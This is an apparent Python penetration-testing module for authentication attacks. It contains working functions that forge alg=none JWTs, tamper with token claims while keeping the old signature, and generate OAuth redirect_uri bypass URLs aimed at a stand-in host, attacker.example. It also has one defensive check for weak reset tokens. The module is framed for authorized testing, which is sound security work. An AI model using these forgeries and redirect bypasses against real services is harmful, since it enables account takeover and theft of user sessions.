"""Authentication-flow testing: JWT forging, OAuth redirect_uri bypass variants,
and reset-token entropy analysis. The account-takeover surface.

Mostly pure functions - they PRODUCE candidate tokens/URLs you (or the agent)
then send against an authorized target and verify by hand. Forging a token is
not a bug; getting the server to ACCEPT it is, so always confirm acceptance.
"""
from __future__ import annotations

import base64
import json
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit


def _b64url_dec(seg: str):
    return json.loads(base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))


def _b64url_enc(obj) -> str:
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).decode().rstrip("=")


def decode_jwt(token: str) -> tuple[dict, dict]:
    h, p = token.split(".")[:2]
    return _b64url_dec(h), _b64url_dec(p)


def forge_jwt_none(token: str, claim_changes: dict | None = None) -> str:
    """Rebuild the token with alg=none and an empty signature, optionally
    changing claims. Tests servers that don't verify the signature."""
    _, payload = decode_jwt(token)
    payload = {**payload, **(claim_changes or {})}
    header = {"alg": "none", "typ": "JWT"}
    return f"{_b64url_enc(header)}.{_b64url_enc(payload)}."


def tamper_claims(token: str, claim_changes: dict) -> str:
    """Change claims while keeping the original (now invalid) signature - tests
    servers that decode but don't actually verify."""
    parts = token.split(".")
    _, payload = decode_jwt(token)
    payload = {**payload, **claim_changes}
    sig = parts[2] if len(parts) > 2 else ""
    return f"{parts[0]}.{_b64url_enc(payload)}.{sig}"


def oauth_redirect_variants(authorize_url: str,
                            attacker: str = "https://attacker.example") -> list[tuple[str, str]]:
    """Classic redirect_uri bypass variants to test against an OAuth authorize URL."""
    parts = urlsplit(authorize_url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    key = next((k for k, _ in pairs if k.lower() in ("redirect_uri", "redirect", "return_uri")), None)
    if not key:
        return []
    orig = dict(pairs).get(key, "")
    host = urlsplit(orig).netloc or "example.com"
    candidates = {
        "full-replace": attacker,
        "subdomain": f"https://{host}.attacker.example",
        "path-append": orig.rstrip("/") + ".attacker.example",
        "at-trick": f"https://{host}@attacker.example",
        "open-redirect-chain": orig.rstrip("/") + "/redirect?url=" + attacker,
        "localhost": "http://localhost/cb",
        "scheme-downgrade": orig.replace("https://", "http://") if orig.startswith("https") else orig,
    }
    out = []
    for label, val in candidates.items():
        q = [(k, val if k == key else v) for k, v in pairs]
        out.append((label, urlunsplit(parts._replace(query=urlencode(q)))))
    return out


def analyze_tokens(tokens: list[str]) -> list[str]:
    """Flag weak reset/verification tokens: too short, sequential, or low-entropy."""
    issues = []
    if not tokens:
        return issues
    lengths = {len(t) for t in tokens}
    if max(len(t) for t in tokens) < 16:
        issues.append(f"short tokens (<=15 chars) - may be brute-forceable (len {sorted(lengths)})")
    if all(t.isdigit() for t in tokens):
        issues.append("purely numeric tokens - small keyspace")
    # near-sequential? (consecutive samples differ little)
    nums = [int(t) for t in tokens if t.isdigit()]
    if len(nums) >= 2 and all(0 < b - a <= 1000 for a, b in zip(sorted(nums), sorted(nums)[1:])):
        issues.append("tokens look sequential/predictable")
    uniq_chars = {c for t in tokens for c in t}
    if len(uniq_chars) <= 16 and max(len(t) for t in tokens) < 32:
        issues.append(f"low character diversity ({len(uniq_chars)} distinct) - low entropy")
    return issues
